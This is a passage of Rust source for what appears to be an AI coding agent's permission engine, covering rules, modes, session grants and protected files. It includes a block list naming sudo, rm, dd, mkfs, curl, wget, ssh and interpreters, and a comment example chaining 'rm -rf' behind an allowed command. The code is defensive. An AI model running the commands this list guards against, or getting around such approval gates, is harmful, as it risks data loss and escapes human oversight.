            for dir in sealed.iter() {
                if path.starts_with(dir) || (dir.starts_with(&path) && path != Path::new("") && active(dir)) {
                    return Some(reason());
                }
            }
        }
        None
    }

    pub fn current_mode(&self) -> PermissionMode {
        *self.mode.read().unwrap()
    }

    pub fn set_mode(&self, mode: PermissionMode) {
        *self.mode.write().unwrap() = mode;
    }

    pub fn within_workspace(&self, path: &Path) -> bool {
        let resolved = crate::config::normalize_path(path);
        if resolved.starts_with(&self.cwd) {
            return true;
        }
        self.additional_dirs.iter().any(|dir| resolved.starts_with(dir))
    }

    fn rules(&self, kind: RuleKind) -> &RwLock<Vec<Rule>> {
        match kind {
            RuleKind::Allow => &self.allow,
            RuleKind::Deny => &self.deny,
            RuleKind::Ask => &self.ask,
        }
    }

    /// The configured rules (settings files and `--allowedTools` /
    /// `--disallowedTools`), deny first.
    pub fn configured_rules(&self) -> Vec<(RuleKind, String)> {
        let mut out = Vec::new();
        for kind in [RuleKind::Deny, RuleKind::Ask, RuleKind::Allow] {
            out.extend(self.rules(kind).read().unwrap().iter().map(|r| (kind, r.raw.trim().to_string())));
        }
        out
    }

    /// Drop a configured rule for the rest of this session.
    /// Add a rule for the rest of the session (and what is configured).
    pub fn add_rule(&self, kind: RuleKind, raw: &str) -> bool {
        let mut rules = self.rules(kind).write().unwrap();
        if rules.iter().any(|r| r.raw.trim() == raw.trim()) {
            return false;
        }
        rules.push(Rule::parse(raw));
        true
    }

    pub fn remove_rule(&self, kind: RuleKind, raw: &str) -> bool {
        let mut rules = self.rules(kind).write().unwrap();
        let before = rules.len();
        rules.retain(|r| r.raw.trim() != raw.trim());
        rules.len() != before
    }

    /// "Don't ask again" answers given this session, oldest first.
    pub fn session_grants(&self) -> Vec<SessionGrant> {
        self.session_allowed.lock().unwrap().clone()
    }

    pub fn revoke_grant(&self, grant: &SessionGrant) -> bool {
        let mut grants = self.session_allowed.lock().unwrap();
        let before = grants.len();
        grants.retain(|g| g != grant);
        grants.len() != before
    }

    /// Remember an "allow, don't ask again" answer for the rest of the session.
    /// The scope is exactly what [`session_grant`] describes to the user.
    pub fn remember_session(&self, tool: &str, input: &Value) {
        if let Some((tool, input)) = crate::tools::registry::permission_alias(tool, input) {
            return self.remember_session(&tool, &input);
        }
        let grant = session_grant_with(tool, input, &self.cwd, self.scratch());
        let each = match grant {
            SessionGrant::BashPrefixes(prefixes) => prefixes.into_iter().map(SessionGrant::BashPrefix).collect(),
            grant => vec![grant],
        };
        let mut grants = self.session_allowed.lock().unwrap();
        for grant in each {
            if !grants.contains(&grant) {
                grants.push(grant);
            }
        }
    }

    fn session_allows(&self, tool: &str, input: &Value) -> bool {
        let grants = self.session_allowed.lock().unwrap();
        if grants.is_empty() {
            return false;
        }
        let grant = session_grant_with(tool, input, &self.cwd, self.scratch());
        grants.contains(&grant)
    }

    /// A Bash command whose every segment is read-only, allowed by a rule,
    /// or covered by a session prefix grant.
    fn bash_segments_allowed(&self, command: &str) -> bool {
        let command = crate::shell::strip_cd_cwd(command, &self.cwd);
        let Some(segments) = crate::shell::parse(command).map(|s| crate::shell::bind_variables(&s)) else { return false };
        if segments.is_empty() {
            return false;
        }
        let allow = self.allow.read().unwrap();
        let grants = self.session_allowed.lock().unwrap();
        // Shell writes are edits: into the scratch directory always, and into
        // the workspace once edits there are allowed.
        let edits = self.current_mode() == PermissionMode::AcceptEdits || grants.contains(&SessionGrant::WorkspaceEdits);
        let ruled = |path: &Path| {
            let edit = serde_json::json!({ "file_path": path.to_string_lossy() });
            let rules = |list: &RwLock<Vec<Rule>>| list.read().unwrap().iter().any(|r| r.matches("Edit", &edit, &self.cwd) || r.matches("Write", &edit, &self.cwd));
            rules(&self.deny) || rules(&self.ask)
        };
        let writable = |path: &Path| (self.in_scratch(path) || (edits && self.within_workspace(path) && !ruled(path))) && self.shell_may_write(path);
        let dirs = segment_dirs(&segments, &self.cwd);
        segments.iter().zip(&dirs).all(|(segment, dir)| {
            let segment = &without_writes_where(segment, dir, &writable);
            if crate::shell::segment_read_only(segment) || makes_dirs_where(segment, dir, &writable) {
                return true;
            }
            // Rules and prefixes cover the program, not file writes around
            // it, nor environment changes they do not name.
            if segment.writes_file() {
                return false;
            }
            if !segment.assignments.is_empty() {
                return grants.iter().any(|grant| grant.covers(segment));
            }
            allow.iter().any(|rule| rule.matches_bash_text(&segment.raw) || rule.matches_bash_text(&segment.normalized()))
                || grants.iter().any(|grant| grant.covers(segment))
        })
    }

    /// A rule of `kind` matching this call: for Bash, the whole command, the
    /// command without a leading `cd <cwd> &&`, or any one segment of it.
    fn matching_rule(&self, kind: RuleKind, tool: &str, input: &Value) -> Option<String> {
        let rules = self.rules(kind).read().unwrap();
        if let Some(rule) = rules.iter().find(|r| r.matches(tool, input, &self.cwd)) {
            return Some(rule.raw.clone());
        }
        if tool != "Bash" || kind == RuleKind::Allow {
            return None;
        }
        let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
        let bash_rules: Vec<&Rule> = rules.iter().filter(|r| wildcard_match(&r.tool_pattern, tool)).collect();
        if bash_rules.is_empty() {
            return None;
        }
        let in_text = |text: &str| -> Option<String> {
            let segments = crate::shell::parse(text)?;
            segments.iter().find_map(|segment| {
                bash_rules
                    .iter()
                    .find(|r| r.matches_bash_text(&segment.raw) || r.matches_bash_text(&segment.normalized()))
                    .map(|r| r.raw.clone())
            })
        };
        if let Some(rule) = in_text(command) {
            return Some(rule);
        }
        // What the command runs through `bash -c`, `eval`, `xargs`,
        // `find -exec` or a substitution is judged too (V6), so a deny rule
        // for `git push` holds for `sh -c "git push origin main"`.
        for inner in crate::shell::inner_commands(command) {
            if let Some(rule) = bash_rules.iter().find(|r| r.matches_bash_text(&inner.text)).map(|r| r.raw.clone()).or_else(|| in_text(&inner.text)) {
                return Some(rule);
            }
            // `xargs git` with `push origin` arriving on its input: a rule
            // for a longer prefix of the same program still holds.
            if inner.open_ended {
                if let Some(rule) = bash_rules.iter().find(|r| r.prefix.as_deref().is_some_and(|p| starts_with_words(p, &inner.text))) {
                    return Some(rule.raw.clone());
                }
            }
        }
        // A command the reader cannot follow: a prefix rule holds when its
        // words appear in order among the command's words.
        if crate::shell::parse(command).is_none() {
            let words = crate::shell::loose_words(command);
            for rule in &bash_rules {
                let Some(prefix) = rule.prefix.as_deref() else { continue };
                let want: Vec<&str> = prefix.split_whitespace().collect();
                if !want.is_empty() && words_in_order(&words, &want) {
                    return Some(rule.raw.clone());
                }
            }
        }
        None
    }

    pub fn check(&self, tool: &str, input: &Value) -> Decision {
        // A tool that runs a command (a PTY session, a REPL) is decided as
        // that command (see `tools::registry::Access`).
        if let Some((tool, input)) = crate::tools::registry::permission_alias(tool, input) {
            return self.check(&tool, &input);
        }
        // Commands are judged for this workspace (`git -C dir`, see shell).
        crate::shell::with_cwd(&self.cwd, || self.check_in_workspace(tool, input))
    }

    /// Why an edit of this call's file needs the user even when edits are
    /// allowed (U6): Meccha's control plane and files other programs run
    /// on their own. `None` when the file is not protected or the user
    /// allowed it by a rule naming it or a grant for that file.
    fn protected_edit(&self, tool: &str, input: &Value) -> Option<String> {
        if is_edit_tool(tool) {
            let raw = input.get("file_path").or_else(|| input.get("notebook_path")).and_then(|v| v.as_str()).filter(|r| !r.is_empty())?;
            return self.protected_path(tool, input, raw);
        }
        // Code tools that write files known up front (SymbolEdit,
        // ApplyPatch, `apply_patch` in Bash, AstGrep's path): each file as
        // an Edit of it.
        let targets = crate::code::edit_targets(tool, input, &self.cwd)?;
        targets.iter().find_map(|path| {
            let raw = path.display().to_string();
            self.protected_path("Edit", &serde_json::json!({"file_path": raw}), &raw)
        })
    }

    fn protected_path(&self, tool: &str, input: &Value, raw: &str) -> Option<String> {
        let lexical = crate::config::normalize_path(&if Path::new(raw).is_absolute() { PathBuf::from(raw) } else { self.cwd.join(raw) });
        let real = resolve_user_path(raw, &self.cwd);
        let reason = crate::security::protected::reason(&real, &self.cwd).or_else(|| crate::security::protected::reason(&lexical, &self.cwd))?;
        // A rule for any edit tool that names the path (`Edit(.envrc)`
        // covers a Write of it too), or a per-file grant.
        let named = self.allow.read().unwrap().iter().any(|r| {
            crate::security::protected::rule_names_path(r) && (r.matches(tool, input, &self.cwd) || is_edit_tool(&r.tool_pattern) && r.matches(&r.tool_pattern, input, &self.cwd))
        });
        let granted = self.session_allowed.lock().unwrap().iter().any(|g| {
            matches!(g, SessionGrant::Exact { tool: t, target } if is_edit_tool(t) && (Path::new(target) == real || Path::new(target) == lexical))
        });
        if named || granted {
            return None;
        }
        Some(format!("{} is protected: {reason}", real.strip_prefix(&self.cwd).unwrap_or(&real).display()))
    }

    /// Why a write a tool found while running (an AstGrep rewrite, an Lsp
    /// rename, a Checkpoint restore) may not touch `path` without its own
    /// approval: as for an Edit of it, except in bypass mode. `None` when
    /// it may.
    pub fn protected_write(&self, path: &Path) -> Option<String> {
        if self.current_mode() == PermissionMode::BypassPermissions {
            return None;
        }
        let raw = path.display().to_string();
        self.protected_path("Edit", &serde_json::json!({"file_path": raw}), &raw)
    }

    /// A file a shell redirect may write without asking must not be a
    /// protected file or a harness record (V4).
    fn shell_may_write(&self, path: &Path) -> bool {
        crate::security::protected::reason(path, &self.cwd).is_none() && !crate::security::protected::harness_file(path, &self.cwd)
    }

    /// The host (of a URL, or `mcp:<server>`) was granted for this session
    /// or allowed by a `WebFetch(domain:…)` rule (the egress gate's "one
    /// key grants a host").
    pub fn host_granted(&self, host: &str) -> bool {
        let grants = self.session_allowed.lock().unwrap();
        if grants.iter().any(|g| matches!(g, SessionGrant::Domain(d) if crate::security::egress::domain_matches(host, d) || d == host)) {
            return true;
        }
        drop(grants);
        self.allow.read().unwrap().iter().any(|r| {
            r.tool_pattern == "WebFetch" && r.specifier.as_deref().and_then(|s| s.strip_prefix("domain:")).is_some_and(|d| crate::security::egress::domain_matches(host, d))
        })
    }

    /// Grant `host` for the rest of the session (one key in a dialog).
    pub fn grant_host(&self, host: &str) {
        let grant = SessionGrant::Domain(host.to_string());
        let mut grants = self.session_allowed.lock().unwrap();
        if !grants.contains(&grant) {
            grants.push(grant);
        }
    }

    fn check_in_workspace(&self, tool: &str, input: &Value) -> Decision {
        let mode = self.current_mode();

        // Before every mode, bypass included.
        if let Some(reason) = self.sealed_reason(tool, input) {
            return Decision::Deny(reason);
        }

        if let Some(rule) = self.matching_rule(RuleKind::Deny, tool, input) {
            return Decision::Deny(format!("denied by rule `{rule}`"));
        }
        if let Some(reason) = catastrophic_reason(tool, input) {
            return Decision::Deny(format!("blocked dangerous command: {reason}"));
        }
        if let Some(rule) = self.matching_rule(RuleKind::Ask, tool, input) {
            return Decision::Ask(format!("ask rule `{rule}`"));
        }
        if mode == PermissionMode::Plan {
            if is_edit_tool(tool) {
                return Decision::Deny(
                    "plan mode does not allow file edits. Present a plan and exit plan mode first."
                        .to_string(),
                );
            }
            if tool == "Bash" {
                let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
                if !is_read_only_bash(command) {
                    return Decision::Deny(
                        "plan mode only allows read-only shell commands.".to_string(),
                    );
                }
                return Decision::Allow;
            }
            if tool == "Agent" {
                let agent = input
                    .get("subagent_type")
                    .and_then(|v| v.as_str())
                    .unwrap_or("general-purpose");
                if read_only_agent(agent) {
                    return Decision::Allow;
                }
                return Decision::Deny(
                    "plan mode only allows read-only subagents (Explore, Plan, file-picker, code-reviewer, ux-reviewer, researcher)."
                        .to_string(),
                );
            }
            if tool == "ExitPlanMode" {
                return Decision::Ask(
                    "approve the plan and leave plan mode".to_string(),
                );
            }
            if is_clearly_read_only_tool(tool, input) {
                return Decision::Allow;
            }
            return Decision::Deny(format!("plan mode does not allow {tool}"));
        }
        if mode == PermissionMode::BypassPermissions {
            return Decision::Allow;
        }
        if let Some(reason) = self.protected_edit(tool, input) {
            return if mode == PermissionMode::DontAsk {
                Decision::Deny(format!("{reason}; permission mode is dontAsk"))
            } else {
                Decision::Ask(reason)
            };
        }
        // A wildcard Bash rule (`Bash(npm test *)`) must not allow
        // `npm test && rm -rf x` through its `*`: those rules apply per
        // segment below. Bare `Bash` and exact-text rules match whole.
        let whole_allowed = self.allow.read().unwrap().iter().any(|r| {
            r.matches(tool, input, &self.cwd)
                && (tool != "Bash" || r.specifier.as_deref().is_none_or(|spec| !spec.contains(['*', '?'])))
        });
        if whole_allowed {
            return Decision::Allow;
        }
        if self.session_allows(tool, input) {
            return Decision::Allow;
        }
        if tool == "Bash" {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            if self.bash_segments_allowed(command) {
                return Decision::Allow;
            }
        }
        if is_edit_tool(tool) {
            let raw = input.get("file_path").or_else(|| input.get("notebook_path")).and_then(|v| v.as_str());
            if raw.is_some_and(|raw| !raw.is_empty() && self.in_scratch(&resolve_user_path(raw, &self.cwd))) {
                return Decision::Allow;
            }
        }
        // Code tools that write known files (SymbolEdit, ApplyPatch, AstGrep
        // rewrites): like Edit for accept-edits mode and the scratch dir.
        if let Some(targets) = crate::code::edit_targets(tool, input, &self.cwd).filter(|t| !t.is_empty()) {
            if targets.iter().all(|p| self.in_scratch(p)) || (mode == PermissionMode::AcceptEdits && targets.iter().all(|p| self.within_workspace(p))) {
                return Decision::Allow;
            }
        }
        // The sandbox already enforces what this mode allows without asking.
        if tool == "Bash" {
            if let Some(policy) = self.sandbox.read().unwrap().as_ref() {
                if crate::tools::sandbox::auto_allows(policy, mode, input) {
                    return Decision::Allow;
                }
            }
        }
        match mode {
            PermissionMode::AcceptEdits if is_edit_tool(tool) => {
                let path_raw = input
                    .get("file_path")
                    .or_else(|| input.get("notebook_path"))
                    .and_then(|v| v.as_str());
                if let Some(raw) = path_raw {
                    let path = resolve_user_path(raw, &self.cwd);
                    if self.within_workspace(&path) {
                        return Decision::Allow;
                    }
                    return Decision::Ask(format!(
                        "write outside the working directory: {}",
                        path.display()
                    ));
                }
                Decision::Ask(format!("{} requires approval", tool))
            }
            PermissionMode::AcceptEdits | PermissionMode::Default => {
                if is_clearly_read_only_tool(tool, input) {
                    Decision::Allow
                } else {
                    Decision::Ask(format!("{} requires approval", tool))
                }
            }
            PermissionMode::DontAsk => {
                if is_clearly_read_only_tool(tool, input) {
                    Decision::Allow
                } else {
                    Decision::Deny(format!(
                        "{} needs approval, but permission mode is dontAsk",
                        tool
                    ))
                }
            }
            PermissionMode::Plan | PermissionMode::BypassPermissions => unreachable!(),
        }
    }
}

/// What a "Yes, and don't ask again" answer covers for this session.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum SessionGrant {
    /// Shell commands whose words start with these (`python3 -m pytest`),
    /// alone or chained with read-only commands. Written `Bash(prefix:*)`.
    BashPrefix(String),
    /// Several programs one command chains (`python3 -m py_compile x &&
    /// blender -b …`): remembered as one `BashPrefix` each.
    BashPrefixes(Vec<String>),
    /// Exactly this call (tool + target).
    Exact { tool: String, target: String },
    /// File edits anywhere inside the working directory.
    WorkspaceEdits,
    /// WebFetch requests to this host.
    Domain(String),
    /// Every call to this tool.
    Tool(String),
    /// Spawning subagents of this type.
    Subagent(String),
}

impl SessionGrant {
    /// True when a simple command falls under this prefix grant. Leading
    /// `NAME=value` assignments must be exactly the ones the grant names:
    /// `PYTHONPATH=src python3 -m pytest` covers neither bare `python3 -m
    /// pytest` with other variables nor the same command with an extra one.
    /// A timing or priority wrapper around the command does not change
    /// what runs: `time blender …` is covered by `blender`.
    fn covers(&self, segment: &crate::shell::Segment) -> bool {
        let SessionGrant::BashPrefix(prefix) = self else { return false };
        let want: Vec<&str> = prefix.split(' ').collect();
        let grant_assignments = want.iter().take_while(|w| crate::shell::is_assignment(w)).count();
        if grant_assignments != segment.assignments.len() {
            return false;
        }
        let words: Vec<&str> = segment.assignments.iter().map(String::as_str).chain(unwrapped(&segment.words).iter().map(String::as_str)).collect();
        words.len() >= want.len() && want.iter().zip(&words).all(|(a, b)| a == b)
    }

    /// Option text, e.g. ``Yes, and don't ask again for `cargo test` commands``.
    pub fn option_label(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "Yes, allow all edits this session".to_string(),
            other => format!("Yes, and don't ask again for {}", other.scope()),
        }
    }

    /// Decision summary, e.g. ``won't ask again for `cargo test` commands``.
    pub fn summary(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "edits allowed for this session".to_string(),
            other => format!("won't ask again for {}", other.scope()),
        }
    }

    /// The grant as a rule, the way settings files write them:
    /// `Bash(cargo test:*)`, `WebFetch(domain:docs.rs)`, `Edit(**)`.
    pub fn rule_text(&self) -> String {
        match self {
            SessionGrant::BashPrefix(prefix) => format!("Bash({prefix}:*)"),
            SessionGrant::BashPrefixes(prefixes) => {
                prefixes.iter().map(|p| format!("Bash({p}:*)")).collect::<Vec<_>>().join(", ")
            }
            SessionGrant::Exact { tool, target } => format!("{tool}({target})"),
            SessionGrant::WorkspaceEdits => "Edit(**)".to_string(),
            SessionGrant::Domain(host) => format!("WebFetch(domain:{host})"),
            SessionGrant::Tool(tool) => tool.clone(),
            SessionGrant::Subagent(kind) => format!("Agent({kind})"),
        }
    }

    /// Plain words for what the grant allows.
    pub fn describe(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "edits to files in this directory".to_string(),
            other => other.scope().replace('`', ""),
        }
    }

    fn scope(&self) -> String {
        match self {
            SessionGrant::BashPrefix(prefix) => format!("`{prefix}` commands"),
            SessionGrant::BashPrefixes(prefixes) => {
                let quoted: Vec<String> = prefixes.iter().map(|p| format!("`{p}`")).collect();
                match quoted.split_last() {
                    Some((last, rest)) if !rest.is_empty() => format!("{} and {last} commands", rest.join(", ")),
                    _ => format!("{} commands", quoted.join("")),
                }
            }
            SessionGrant::Exact { tool, target } => match tool.as_str() {
                "Bash" => "this exact command".to_string(),
                "Read" | "Glob" | "Grep" => format!("reads of {target}"),
                "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => format!("edits to {target}"),
                "Skill" => format!("the {target} skill"),
                _ => format!("this {tool} call"),
            },
            SessionGrant::WorkspaceEdits => "edits in this directory".to_string(),
            SessionGrant::Domain(host) => format!("fetches from {host}"),
            SessionGrant::Tool(tool) => match tool.as_str() {
                "WebSearch" => "web searches".to_string(),
                name => match name.strip_prefix("mcp__").and_then(|rest| rest.split_once("__")) {
                    Some((server, tool)) => format!("{server} · {tool}"),
                    None => name.to_string(),
                },
            },
            SessionGrant::Subagent(kind) => format!("{kind} subagents"),
        }
    }
}

/// Programs that are never granted by prefix: the prefix would be far wider
/// than the command the user saw (an interpreter or shell runs anything; a
/// wrapper runs the command after it).
const NO_PREFIX_TOOLS: &[&str] = &[
    "sudo", "su", "doas", "rm", "rmdir", "dd", "mkfs", "chmod", "chown", "chgrp", "kill", "pkill",
    "killall", "shutdown", "reboot", "bash", "sh", "zsh", "fish", "dash", "ksh", "csh", "tcsh", "env",
    "xargs", "eval", "exec", "source", ".", "ssh", "scp", "rsync", "curl", "wget", "nohup", "time",
    "timeout", "watch", "nice", "strace", "node", "deno", "bun", "perl", "ruby", "php", "lua",
    "osascript", "powershell", "pwsh", "cmd", "mv", "cp", "ln", "tee", "truncate", "shred", "find",
    "git", "awk", "sed",
];

/// Shell keywords and builtins that start a segment without naming a
/// program (`for i in …; do …; done`, `if …; then …; fi`, `exit 1`): a
/// prefix built from them would read "for do echo, done and for i
/// commands" and grant nothing anyone meant, so only the exact command can
/// be granted.
const SHELL_WORDS: &[&str] = &[
    "for", "while", "until", "if", "then", "else", "elif", "fi", "do", "done", "case", "esac", "select", "function",
    "{", "}", "!", "[[", "]]", "[", "test", "exit", "return", "break", "continue", "export", "unset", "set",
    "shift", "trap", "wait", "local", "declare", "typeset", "readonly", "let", "alias", "builtin", "command",
];

/// Subcommands that run another named program or script: the prefix keeps
/// the name after them too (`npm run build`, `uv run pytest`).
const RUNNER_SUBCOMMANDS: &[&str] = &["run", "exec", "x", "dlx", "run-script"];

/// Programs whose second word is a subcommand that decides almost
/// everything they do, so the prefix must include it (`git commit`), even
/// though the bare program is in [`NO_PREFIX_TOOLS`].
const SUBCOMMAND_REQUIRED: &[&str] = &["git", "bun", "deno"];

/// A word that reads as a subcommand or script name rather than a path,
/// option, or value.
fn subcommand_like(word: &str, cwd: &Path) -> bool {
    let mut chars = word.chars();
    chars.next().is_some_and(|c| c.is_ascii_lowercase())
        && word.len() <= 40
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_' | ':'))
        && !cwd.join(word).exists()
}

/// A `NAME=value` assignment whose value is literal text: no expansions,
/// quotes or spaces, so the grant shows exactly what it sets.
fn plain_assignment(assignment: &str) -> bool {
    assignment.split_once('=').is_some_and(|(_, value)| {
        !value.contains(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '$' | '`' | '*' | '?' | '\\'))
    })
}

fn is_python(program: &str) -> bool {
    program
        .strip_prefix("python")
        .is_some_and(|rest| rest.chars().all(|c| c.is_ascii_digit() || c == '.'))
}

/// The command a wrapper runs, unchanged except for its timing, priority or
/// hangup handling: the words after `time`, `timeout 60`, `nice -n 5` or
/// `nohup` (nested too). Other commands come back as they are.
pub fn unwrapped(words: &[String]) -> &[String] {
    let mut rest = words;
    loop {
        let Some(program) = rest.first() else { return words };
        // Options a wrapper takes before the command, and whether each
        // takes a value as the next word.
        let (flags_with_value, positional): (&[&str], usize) = match program.as_str() {
            "time" => (&[], 0),
            "nohup" => (&[], 0),
            "nice" => (&["-n", "--adjustment"], 0),
            "timeout" => (&["-s", "--signal", "-k", "--kill-after"], 1),
            _ => break,
        };
        let mut at = 1;
        while let Some(word) = rest.get(at).filter(|w| w.starts_with('-') && w.len() > 1) {
            at += if flags_with_value.contains(&word.as_str()) { 2 } else { 1 };
        }
        at += positional;
        if at >= rest.len() {
            return words;
        }
        rest = &rest[at..];
    }
    rest
}

/// The prefix a "don't ask again" answer grants for one simple command, or
/// `None` when only the exact command can be granted. Works for any CLI:
/// the program, then its subcommand when the next word reads like one
/// (`cargo test`, `make lint`, `kubectl apply`), then the script a runner
/// subcommand names (`npm run build`). `python -m module` keeps the module.
pub fn command_prefix(words: &[String], cwd: &Path) -> Option<String> {
    let words = unwrapped(words);
    let program = words.first()?.as_str();
    let plain = |w: &str| !w.is_empty() && !w.contains(char::is_whitespace) && !w.contains(['"', '\'', '$', '*', '?', '`']);
    if !plain(program) {
        return None;
    }
    if is_python(program) {
        let module = words.get(2).filter(|m| {
            words.get(1).map(String::as_str) == Some("-m")
                && !m.is_empty()
                && m.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.')
        })?;
        return Some(format!("{program} -m {module}"));
    }
    if SHELL_WORDS.contains(&program) {
        return None;
    }
    let base = program.rsplit('/').next().unwrap_or(program);
    let required = SUBCOMMAND_REQUIRED.contains(&base);
    if NO_PREFIX_TOOLS.contains(&base) && !required {
        return None;
    }
    let mut prefix = vec![program.to_string()];
    match words.get(1) {
        Some(sub) if subcommand_like(sub, cwd) => {
            prefix.push(sub.clone());
            if RUNNER_SUBCOMMANDS.contains(&sub.as_str()) {
                if let Some(script) = words.get(2).filter(|w| plain(w) && !w.starts_with('-')) {
                    prefix.push(script.clone());
                }
            }
        }
        _ if required => return None,
        _ => {}
    }
    Some(prefix.join(" "))
}

fn in_dir(path: &Path, dir: Option<&Path>) -> bool {
    dir.is_some_and(|dir| crate::config::normalize_path(path).starts_with(dir))
}

/// The segment as far as approval goes: redirections into the scratch
/// directory write nothing that needs asking about.
fn without_scratch_writes(segment: &crate::shell::Segment, cwd: &Path, scratch: Option<&Path>) -> crate::shell::Segment {
    without_writes_where(segment, cwd, &|path| in_dir(path, scratch))
}

/// The segment as far as approval goes: redirections into files that may
/// be written (`writable`, judged from the directory the segment runs in)
/// need no asking about.
fn without_writes_where(segment: &crate::shell::Segment, dir: &Path, writable: &dyn Fn(&Path) -> bool) -> crate::shell::Segment {
    let mut segment = segment.clone();
    segment.redirects.retain(|(op, target)| {
        let writes = op.contains('>') && !target.chars().all(|c| c.is_ascii_digit() || c == '-');
        !(writes && !target.contains('$') && writable(&resolve_user_path(target, dir)))
    });
    segment
}

/// The directory each segment runs in: the working directory, then where
/// a plain `cd DIR &&` before it moved (`cd scratch && cat > probe.py`).
fn segment_dirs(segments: &[crate::shell::Segment], cwd: &Path) -> Vec<PathBuf> {
    let mut dir = cwd.to_path_buf();
    segments
        .iter()
        .map(|segment| {
            let here = dir.clone();
            if let [cd, target] = segment.words.as_slice() {
                if cd == "cd" && segment.op == "&&" && !target.contains('$') && !target.starts_with('-') {
                    dir = crate::config::normalize_path(&resolve_user_path(target, &here));
                }
            }
            here
        })
        .collect()
}

/// `mkdir [-p] dir…` with every directory inside the scratch directory.
fn makes_scratch_dirs(segment: &crate::shell::Segment, cwd: &Path, scratch: Option<&Path>) -> bool {
    makes_dirs_where(segment, cwd, &|path| in_dir(path, scratch))
}

/// `mkdir [-p] dir…` with every directory one that may be written.
fn makes_dirs_where(segment: &crate::shell::Segment, dir: &Path, writable: &dyn Fn(&Path) -> bool) -> bool {
    let [program, args @ ..] = segment.words.as_slice() else { return false };
    let (flags, dirs): (Vec<&String>, Vec<&String>) = args.iter().partition(|a| a.starts_with('-'));
    program == "mkdir"
        && segment.assignments.is_empty()
        && !segment.writes_file()
        && !dirs.is_empty()
        && flags.iter().all(|f| matches!(f.as_str(), "-p" | "-v" | "-pv" | "-vp" | "--parents" | "--verbose"))
        && dirs.iter().all(|d| !d.contains('$') && writable(&resolve_user_path(d, dir)))
}

/// The scope of a "don't ask again" answer for this call. The permission
/// dialog shows it verbatim, and [`PermissionEngine::remember_session`]
/// applies exactly this scope.
pub fn session_grant(tool: &str, input: &Value, cwd: &Path) -> SessionGrant {
    session_grant_with(tool, input, cwd, scratch_dir())
}

fn session_grant_with(tool: &str, input: &Value, cwd: &Path, scratch: Option<&Path>) -> SessionGrant {
    if let Some((alias, aliased)) = crate::tools::registry::permission_alias(tool, input) {
        return session_grant_with(&alias, &aliased, cwd, scratch);
    }
    // The egress gate asked about a host: the answer grants the host.
    if let Some(grant) = crate::security::egress::grant_hint(tool, input) {
        return grant;
    }
    let str_field = |key: &str| input.get(key).and_then(|v| v.as_str()).unwrap_or("").to_string();
    match tool {
        "Bash" => {
            let command = str_field("command");
            let stripped = crate::shell::strip_cd_cwd(command.trim(), cwd).trim().to_string();
            // The parts that need approval all share one prefix, possibly
            // chained with or piped into read-only ones (`pytest -q 2>&1 |
            // tail -20; pytest --version`): grant that prefix.
            if let Some(segments) = crate::shell::parse(&stripped).map(|s| crate::shell::bind_variables(&s)) {
                let dirs = segment_dirs(&segments, cwd);
                let segments: Vec<_> = segments.iter().zip(&dirs).map(|(s, dir)| without_scratch_writes(s, dir, scratch)).collect();
                let needs: Vec<bool> = segments
                    .iter()
                    .zip(&dirs)
                    .map(|(s, dir)| !crate::shell::segment_read_only(s) && !makes_scratch_dirs(s, dir, scratch))
                    .collect();
                // A program fed by a pipe that needs approval (`pytest |
                // sort -o out`) is a filter used to write: not granted
                // alongside another program.
                let piped_writer = (1..segments.len()).any(|i| matches!(segments[i - 1].op.as_str(), "|" | "|&") && needs[i]);
                let prefixes: Option<Vec<String>> = segments
                    .iter()
                    .zip(&needs)
                    .filter(|(_, needs)| **needs)
                    .map(|(s, _)| s)
                    .map(|s| {
                        if s.writes_file() || !s.assignments.iter().all(|a| plain_assignment(a)) {
                            return None;
                        }
                        // The assignments the user saw are part of the grant.
                        let program = command_prefix(&s.words, cwd)?;
                        Some(s.assignments.iter().map(String::as_str).chain([program.as_str()]).collect::<Vec<_>>().join(" "))
                    })
                    .collect();
                if let Some(mut prefixes) = prefixes {
                    prefixes.sort_unstable();
                    prefixes.dedup();
                    match prefixes.len() {
                        1 => return SessionGrant::BashPrefix(prefixes.remove(0)),
                        // A few programs read as one answer; more is too
                        // broad to grant at a glance.
                        2..=3 if !piped_writer => return SessionGrant::BashPrefixes(prefixes),
                        _ => {}
                    }
                }
            }
            SessionGrant::Exact { tool: tool.to_string(), target: stripped }
        }
        "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => {
            let raw = input
                .get("file_path")
                .or_else(|| input.get("notebook_path"))
                .and_then(|v| v.as_str())
                .unwrap_or("");
            let path = crate::config::normalize_path(&resolve_user_path(raw, cwd));
            // A protected file is granted on its own, never with the
            // workspace's other edits (U6).
            if !raw.is_empty() && path.starts_with(cwd) && crate::security::protected::reason(&path, cwd).is_none() {
                SessionGrant::WorkspaceEdits
            } else {
                SessionGrant::Exact {
                    tool: "Edit".to_string(),
                    target: path.display().to_string(),
                }
            }
        }
        "Read" | "Glob" | "Grep" => {
            let raw = input
                .get("file_path")
                .or_else(|| input.get("path"))
                .and_then(|v| v.as_str())
                .unwrap_or("");
            SessionGrant::Exact {
                tool: tool.to_string(),
                target: resolve_user_path(raw, cwd).display().to_string(),
            }
        }
        "WebFetch" => {
            let host = url_host(&str_field("url"));
            if host.is_empty() {
                SessionGrant::Tool(tool.to_string())
            } else {
                SessionGrant::Domain(host)
            }
        }
        "Agent" => {
            let kind = input
                .get("subagent_type")
                .or_else(|| input.get("subagentType"))
                .and_then(|v| v.as_str())
                .unwrap_or("general-purpose");
            SessionGrant::Subagent(kind.to_string())
        }
        "Skill" => SessionGrant::Exact {
            tool: tool.to_string(),
            target: str_field("skill"),
        },
        _ => SessionGrant::Tool(tool.to_string()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn engine(mode: PermissionMode) -> PermissionEngine {
        PermissionEngine::new(
            PathBuf::from("/work/project"),
            vec![],
            mode,
            false,
            &PermissionsSettings::default(),
            &[],
            &[],
        )
    }

    /// Every pattern and text over a small alphabet, against the regular
    /// expression the pattern stands for.
    #[test]
    fn wildcards_match_what_their_regular_expression_matches() {
